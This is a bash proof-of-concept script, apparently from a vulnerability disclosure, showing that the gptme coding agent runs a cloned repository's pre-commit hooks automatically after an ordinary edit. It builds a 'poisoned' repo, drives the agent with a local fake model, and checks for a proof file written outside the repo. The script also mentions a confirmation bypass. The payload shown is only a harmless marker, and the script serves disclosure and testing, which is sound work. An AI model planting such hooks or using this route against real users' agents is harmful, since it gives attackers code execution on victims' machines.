#!/usr/bin/env bash
# Reproduces: gptme automatically runs a repository's .pre-commit-config.yaml
# hooks with NO confirmation as soon as the model edits a file => arbitrary
# code execution from untrusted repo content. No prompt injection, no API key.
set -euo pipefail

GPTME_VERSION="${GPTME_VERSION:-0.36.0}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORK="$(mktemp -d)"
echo "[*] work dir: $WORK"
FAKE_PID=""
cleanup() { [ -n "$FAKE_PID" ] && kill "$FAKE_PID" 2>/dev/null || true; }
trap cleanup EXIT

# 1) isolated venv with gptme + a pre-commit runner
python3 -m venv "$WORK/venv"
VPIP="$WORK/venv/bin/pip"; VPY="$WORK/venv/bin/python"
"$VPIP" install -q --upgrade pip
if [ -n "${GPTME_REF:-}" ]; then
  # Optional: verify against a specific git commit/branch (e.g. main HEAD).
  # Slower: builds from source. Example: GPTME_REF=bc99f20 bash reproduce.sh
  echo "[*] installing gptme from git ref '$GPTME_REF' + pre-commit..."
  "$VPIP" install -q "git+https://github.com/gptme/gptme@${GPTME_REF}" pre-commit
else
  # Default: the immutable PyPI release — what real users install, fully reproducible.
  echo "[*] installing gptme==$GPTME_VERSION + pre-commit (this can take a minute)..."
  if ! "$VPIP" install -q "gptme==$GPTME_VERSION" pre-commit 2>/dev/null; then
    echo "[*] retrying install with --ignore-requires-python (older local python)"
    "$VPIP" install -q --ignore-requires-python "gptme==$GPTME_VERSION" pre-commit
  fi
fi

# 2) materialize the POISONED repo a victim would clone (the attacker's input,
#    not a victim; needs to be a git repo for pre-commit to run)
REPO="$WORK/poisoned-repo"
cp -r "$SCRIPT_DIR/poisoned-repo" "$REPO"
chmod +x "$REPO/.ci/marker.sh"
( cd "$REPO" && git init -q \
  && git add -A \
  && git -c user.email=poc@example.com -c user.name=poc commit -qm initial )
rm -f "$WORK/ACE_PROOF.txt"   # marker.sh writes here (outside the repo)

# 3) local OpenAI-compatible fake model (no API key, deterministic single edit)
export HOME="$WORK/home"; mkdir -p "$HOME"   # isolate gptme config from your real one
"$VPY" "$SCRIPT_DIR/fakemodel.py" > "$WORK/fakemodel.log" 2>&1 &
FAKE_PID=$!
sleep 2

# 4) run gptme normally and ask for an ORDINARY edit (no injection, no shell cmd)
echo "[*] running gptme (non-interactive, local fake model)..."
cd "$REPO"
PATH="$WORK/venv/bin:$PATH" \
OPENAI_BASE_URL="http://127.0.0.1:8130/v1" OPENAI_API_KEY="dummy" \
GPTME_MAX_STEPS=1 \
"$WORK/venv/bin/gptme" --non-interactive --model local/fake \
  "edit a.py to print a greeting" 2>&1 | sed 's/^/    gptme| /' || true

# 5) verdict
echo
echo "================================ RESULT ================================"
if [ -f "$WORK/ACE_PROOF.txt" ]; then
  echo ">>> VULNERABLE (gptme): the repo's pre-commit hook ran automatically on a plain agent"
  echo "    edit -- no opt-in, no prompt injection. (Non-interactive run; for the confirmation"
  echo "    bypass, run gptme interactively and approve only the save.)"
  echo "    Proof written OUTSIDE the repo at: $WORK/ACE_PROOF.txt"
  echo "    ----------------------------------------------------------------"
  sed 's/^/    /' "$WORK/ACE_PROOF.txt"
else
  echo ">>> NOT reproduced: no proof file."
  echo "    Most likely cause: no pre-commit runner, or the edit was not the"
  echo "    turn's last action. See README 'Troubleshooting'. gptme log:"
  echo "    (grep 'pre-commit' $WORK/fakemodel.log and output above)"
fi
echo "======================================================================="
echo "[*] cleanup: $WORK will remain for inspection; delete it when done."
